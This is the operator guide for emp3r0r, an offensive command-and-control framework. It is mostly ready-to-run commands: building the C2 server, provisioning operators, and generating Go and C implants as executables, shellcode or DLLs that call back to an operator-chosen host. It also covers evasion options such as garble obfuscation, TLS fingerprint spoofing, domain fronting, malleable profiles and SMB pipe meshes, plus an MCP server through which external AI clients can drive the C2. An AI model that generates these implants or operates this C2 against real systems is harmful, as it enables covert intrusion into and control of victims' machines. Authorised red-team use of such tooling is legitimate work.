# Operator Guide

This guide covers building and starting the C2 server, setting up an operator machine (Linux or Windows container), and generating Go or C agents. The console runs in tmux; see [TMUX.md](TMUX.md) for keybindings.

The C2 server publishes random ports and runs directly on the host (not containerized).

## 1. C2 server

### Build

Building requires Docker or Podman on the build host (no local Go toolchain):

```bash
git clone --depth=1 https://github.com/jm33-m0/emp3r0r.git && cd emp3r0r
./install.py
```

`./install.py` builds the C2 and operator tools in a throwaway container and packages `core/emp3r0r-operator-kit.tar.zst`. The kit ships the pinned Go toolchain, garble, and editable `go_agent` source so `generate` compiles agents on demand.

Common `install.py` options:

| Option | Meaning |
| :--- | :--- |
| `--operator-image` | Also build and export the Windows/Docker operator image (`core/emp3r0r-operator-image.tar.zst`). |
| `--prebuilt-agents` / `--full` / `--targets` | Prebuild fallback release artifacts. |
| `--agent-tags '...'` | Exact optional `with_*` tags for prebuilt artifacts (`--list-agent-tags` prints all tags). |
| `--disable-garble` / `--garble PATH` | Skip garble obfuscation for faster builds, or supply a custom garble binary. |
| `--magic-string VALUE` | Pin and persist the check-in pre-shared key (also `EMP3R0R_MAGIC_STRING`). |
| `--debug` / `--skip-build` | Enable debug builds or skip rebuilding binaries. |

### Start

```bash
emp3r0r server --c2-hosts 1.2.3.4 --http-port 12345 --operator-port 13377 --operators alice bob carl
```

`--operators` provisions WireGuard identities on first start (comma-separated, repeated, positional, or a count such as `--operators 3`), saves them in `wg_config.json`, and prints the credential table. Subsequent starts keep `wg_config.json` unchanged and refuse `--operators`; add operators later without invalidating existing keys using `--add-operator`:

```bash
emp3r0r server --c2-hosts 1.2.3.4 --add-operator dave erin
```

To reset all operator keys, delete `wg_config.json` and restart.

> [!WARNING]
> Local services bound on the server are reachable by operators over the WireGuard subnet. Firewall anything that should not be exposed.

### Multiple operators and audit log

Each operator is authenticated by its cryptokey-routed WireGuard peer IP:

- **Single-owner target claims**: `target <agent>` claims the agent; other operators see the owner in the `Operator` column and are refused until the owner switches targets, disconnects, or hits the server-owned idle timeout.
- **Owner-scoped work**: SOCKS5 pivots, FTP streams, and WWW download relays belong strictly to the operator that started them.
- **Audit log**: every action and denial (`connect`, `claim`, `command`, `forget_agent`, `sign_agent`, `ftp_register`, `socks5_start`, `set_idle_timeout`, `resume`) is appended to `~/.emp3r0r/operator_audit.log` (`0600`).

### Upgrades and `MagicString`

`MagicString` is the build-time pre-shared check-in key persisted on the build host in `~/.emp3r0r/magic_string` (`0600`) and embedded via `-ldflags` on every build so upgrades stay compatible with deployed agents. Back it up alongside `wg_config.json`; losing it means newly built servers/agents cannot talk to existing deployments.

## 2. Operator machine setup

Copy `core/emp3r0r-operator-kit.tar.zst` to the operator machine.

### Linux (native)

```bash
tar --zstd -xpf emp3r0r-operator-kit.tar.zst
cd ./emp3r0r-operator-kit && ./install.py
emp3r0r client --operator-port 13377 --server-wg-key '<SERVER_WG_KEY>' --server-wg-ip '<SERVER_WG_IP>' --operator-wg-ip '<OPERATOR_WG_IP>' --operator-wg-key '<OPERATOR_WG_KEY>' --c2-host 1.2.3.4
```

### Windows (container)

Build with `./install.py --operator-image` on the Linux build host, copy `core/emp3r0r-operator-image.tar.zst` to Windows, load it, and run with `-it` and a persistent volume for `/root/.emp3r0r`:

```powershell
docker load -i "emp3r0r-operator-image.tar.zst"
docker run -it --rm -v emp3r0r-operator:/root/.emp3r0r emp3r0r-operator:latest emp3r0r client --operator-port 13377 --server-wg-key '<SERVER_WG_KEY>' --server-wg-ip '<SERVER_WG_IP>' --operator-wg-ip '<OPERATOR_WG_IP>' --operator-wg-key '<OPERATOR_WG_KEY>' --c2-host 1.2.3.4
```

If `--operator-image` was omitted, build the image from the extracted kit with `docker build -t emp3r0r-operator:latest .`.

Container capability notes (default WireGuard runs in userspace and needs no extra privileges):

- **`tun2socks`**: requires `--cap-add NET_ADMIN --device /dev/net/tun` (or `--privileged` if Docker Desktop does not expose `/dev/net/tun`).
- **`proxy-ns`**: requires `--privileged` (or use native Linux / plain `socks_start`).

### Workspace

State lives in `~/.emp3r0r` (`EMP3R0R_WORKSPACE` overrides): `emp3r0r.json`, WireGuard keys, `file-get/`, generated payloads, and `emp3r0r.log`. Buildable modules are copied into the workspace where edits take precedence over the read-only installed tree; delete the workspace copy to pick up a newly installed version.

## 3. Generate agent payloads

### Go agent (`generate`)

```bash
# Direct C2 agent (slim HTTP polling by default)
generate --type linux_executable --arch amd64 --cc your.domain.com

# Mesh gateway (reachable directly from C2) and mesh peer
generate --type linux_executable --arch amd64 --cc your.domain.com --p2p --direct-c2 --p2p-transport mtls
generate --type linux_executable --arch amd64 --cc your.domain.com --p2p --p2p-transport mtls --peers 1.2.3.4

# Windows SMB named-pipe mesh peer (mixed-transport meshes route automatically; KCP is mesh-only)
generate --type windows_executable --arch amd64 --cc your.domain.com --p2p --p2p-transport smb

# Explicit build tags and kill date (default 60 days; pass none to disable)
generate --type linux_executable --arch amd64 --cc your.domain.com --agent-tags 'with_quic with_utls' --kill-date 2030-01-02
```

Payloads are named by feature and a short random ID (`agent_<os>_<arch>_<kind>_..._<id>`).

### C agent (`generate_c`)

`generate_c` compiles the native C agent on demand from `core/c_agent` with a per-build config key:

```bash
generate_c --type linux_glibc --arch amd64 --cc your.domain.com
generate_c --type linux_musl --arch arm64 --cc your.domain.com --interval 60 --jitter 50 --poll-window 5 --offline-grace 0
generate_c --type linux_glibc --arch amd64 --cc your.domain.com --format shellcode
generate_c --type windows_gnu --arch amd64 --cc your.domain.com --format pico
generate_c --type windows_gnu --arch amd64 --cc https://your.domain.com --transport winhttp
```

| Flag | Values / Default | Notes |
| :--- | :--- | :--- |
| `--type` | `linux_glibc` (default), `linux_musl`, `windows_gnu` | `riscv64` requires `linux_musl`. |
| `--arch` | Linux: `amd64`, `386`, `arm`, `arm64`, `riscv64`; Windows: `amd64`, `386`, `arm64` | `--format shellcode` requires `amd64` + `linux_glibc`. |
| `--format` | `exe` (default), `so`, `shellcode` (Linux malasada PIC), `dll` / `pico` (Windows) | `--spec` overrides `pico/agent.spec`. Pass Linux `shellcode` to `stager_linux --agent-pic`. |
| `--transport` | `mbedtls` (default TLS+HTTP), `http_raw`, `winhttp` (Windows), `libcurl`/`libssl`/`tor` (Linux), or custom `transport_<name>.c` | Windows accepts `mbedtls`, `http_raw`, and `winhttp`. |
| `--resolver` / `--doh` | `doh` (default, `https://1.1.1.1/dns-query`), `system`, or custom | Override to `system` for internal C2 hostnames. |
| `--crypto` / `--gzip` | `mbedtls` (default) or `openssl` (Linux); `miniz` (default) or `none` | Windows always uses vendored mbedTLS. |
| `--interval` / `--jitter` / `--poll-window` / `--offline-grace` | Sleep seconds, jitter %, awake window, last-seen grace (`0` auto-derives) | Consecutive failures back off exponentially up to 24h. |
| `--kill-date` | RFC3339, `YYYY-MM-DD`, Unix seconds, or `none` | Defaults to 60 days from build. |

Output follows `c_agent_<platform>_<arch>_<format>_..._<id>` (`.so` for shared object, `.bin` for shellcode/pico). Malleable HTTP profiles are configured under `malleable_c2` in `emp3r0r.json`.

### C2 transports and Go build tags

The C2 server includes every built-in transport automatically. `generate` derives the minimal Go `with_*` tags from its flags; pass `--agent-tags` to override (must still satisfy the chosen channel) or `generate --list-agent-tags` for the full list.

| Scenario | Go Build Tags |
| :--- | :--- |
| Slim HTTP polling (`crypto/tls`) | *(none)* |
| Randomized TLS fingerprint (uTLS) | `with_utls` |
| HTTP/2 duplex (`--c2-channel-mode h2conn`) | `with_h2conn` |
| QUIC (`--c2-channel-mode quic`) | `with_quic` |
| ECH behind an ECH-capable CDN | `with_doh with_ech with_utls` |
| P2P mesh (relay + gossip) | `with_mesh with_kcp` |
| Tor custom transport (reference) | `with_transport_tor` |
| All built-in features | `with_mesh with_kcp with_h2conn with_quic with_utls with_doh with_ech with_netlink with_uring` |

| C2 Listener | Transport |
| :--- | :--- |
| `cc_http_port` / `CCHTTPPort` (TCP) | Plain HTTP `http_poll` |
| `CCH2Port` (TCP) | TLS frontend (`h2conn` + HTTPS `http_poll`) |
| `CCH2Port` (UDP) | QUIC |
| `bridge_socket` (Unix) | External custom transport bridges |

- **TLS front proxy / CDN**: pass an explicit URL (`--cc https://front.example.com`). For ECH behind an ECH-capable CDN, pass `--doh https://1.1.1.1/dns-query --ech c2.example.com` (mandatory once set; omit if the edge does not publish ECH).
- **QUIC**: obfuscates datagrams with a `MagicString`-derived key by default; pass `--quic-standard-key` to speak stock QUIC (sets `quic_standard_key: true` in `emp3r0r.json`; restart the C2 after changing it). QUIC is UDP-only and does not use `--proxy` or P2P mesh.
- **Custom transports**: use a compiled agent dialer + local bridge process over `bridge.sock`; see [CUSTOM_C2.md](CUSTOM_C2.md).

## 4. Runtime controls, MCP, and tmux

- **Live sleep tuning**: `sleep --interval <1-86400> [--jitter <0-100>]` (MCP: `set_sleep`) updates the selected agent's cadence without reconnecting; restarts restore the compiled profile.
- **Remote path completion**: off by default to avoid `!ls_dir` noise on keystrokes; set `EMP3R0R_REMOTE_COMPLETION=1` in the environment or `operator.env` to enable.
- **MCP server**: run `emp3r0r mcp` for external AI clients (see [MCP.md](MCP.md)).
- **tmux quick reference**: prefix is <kbd>Ctrl</kbd>+<kbd>x</kbd> (<kbd>Ctrl</kbd>+<kbd>b</kbd> is unbound); <kbd>Ctrl</kbd>+<kbd>x</kbd> <kbd>c</kbd> new window, <kbd>z</kbd> zoom pane, <kbd>_</kbd>/<kbd>-</kbd> split, <kbd>h</kbd>/<kbd>j</kbd>/<kbd>k</kbd>/<kbd>l</kbd> move panes, <kbd>Shift</kbd>+drag copies to OS clipboard, <kbd>Ctrl</kbd>+<kbd>x</kbd> <kbd>?</kbd> lists all bindings. Full reference in [TMUX.md](TMUX.md).
